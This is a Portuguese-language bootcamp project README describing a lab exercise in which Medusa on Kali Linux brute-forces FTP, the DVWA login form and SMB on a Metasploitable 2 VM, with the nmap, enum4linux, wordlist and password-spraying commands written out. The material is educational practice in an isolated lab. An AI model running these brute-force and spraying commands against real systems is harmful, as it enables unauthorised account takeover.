# BootcampCibersegurancaProjetoDIO_1
Entrega de projeto para conclusão do Módulo: Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Nesta simulação foram realizados testes de Brute Force no Kali Linux a partir da utilização do Medusa. Outros tipos de ataques foram estudados como Ataque de Dicionário, Ataque de Permultação, Ataque Híbrido, Password Spraying e Credential Stuffing. Também outras ferramentas além do Medusa como Hydra, Ncrack, John the ripper, Wpscan e Patator.

O ataque com Medusa foi simulado dentro de uma VM com instalação do Kali Linux, em ataque a uma segunda VM contendo Sistema Operacional Metasploitable 2, onde foi criado um Snapshot para salvar as suas configurações iniciais caso algum dos testes realizados afetasse a sua configuração.

1. Inicialmente, na VM com Metasploitable 2 foi utilizado o comando a seguir para identificar o seu IP:
     <IP A>

2. Posteriormente, na VM com Kali Linux:
2.2. Para identificar se as VM estão na mesma rede:
     <Ping -c 3 +IPmetasploitable2>

2.3. Para identificar os serviços e as versões que ele está rodando em cada uma destas portas:
     <Nmap -sV -p 21,22,80,445,139 +IPmetasploitable2>

2.4. Para tentar acessar o FTP da Metasploitable2 (no entanto ainda não foi possível):
     <FTP +IPmetasploitable2>

2.5. Para criar wordlists de login e senha para testes de Força Bruta:
     <echo -e "user\nmsfadmin\nadmin\nroot" > users.txt>
     <echo -e "123456\password\nqwerty\nmsfadmin" > pass.txt>

2.6. Para realizar combinações de logins e senhas criados nos comandos acima:
     <Medusa -h +IPmetasploitable2 -U users.txt -P pass.txt -M ftp -t 6>

2.7. Com o login e senhas descobertos no comando anterior, foi possível acessar a VM do Metasploitable2 a partir do comando:
     <FTP +IPmetasploitable2>

Além dos testes mencionados referente a acesso do FTP da VM, também foi realizado teste de acesso a um Formulário de Login Web a seguir:
<HTTP://IPmetasploitable2/dvwa/login.php>. Onde ao acessar o F12, NETWORK é possível enxergar tudo que o usuário está enviando e recebendo durante a sua interação com o site, ao tentar acessar e clicar na linha do erro ocorrido POST, e depois REQUEST é possível enxergar a tentativa de login e senhas inseridos para tentar acessar o formulário. Aqui foram novamente criadas wordlists para identificação de usuário e senha, com Medusa, com os seguintes comandos:
1. <echo -e "user\nmsfadmin\nadmin\nroot" > users.txt>
2. <echo -e "123456\password\nqwerty\nmsfadmin" > pass.txt>
3. <Medusa -h +IPmetasploitable2 -U users.txt -P pass.txt -M HTTP \
   -m PAGE: '/DVWA/login.php'\
   -m FORM: 'username=^USER^&password=^PASS^&login=login'\
   -m 'FAIL=Login Failed' -t 6>
4. <Medusa -M HTTP -Q>

Também foi realizado teste de Ataque em Cadeia com Enumeração SMB e Password Spraying:
1. <Enum4linux -A +IPmetasploitable2 | tee enum4_output.txt>
2. <Less enum4_output.txt>
3. <echo -e "user\nmsfadmin\nadmin\nroot" > smb_users.txt>
4. <echo -e "password\n123456\nwelcome123\nmsfadmin" > senhas_spray.txt>
5. <Medusa -h +IPmetasploitable2 -U smb_users.txt -P senhas_spray.txt -M SMBNT -t 2 -T 50>
6. <SMBclient -L //+IPmetasploitable2 -U msfadmin>
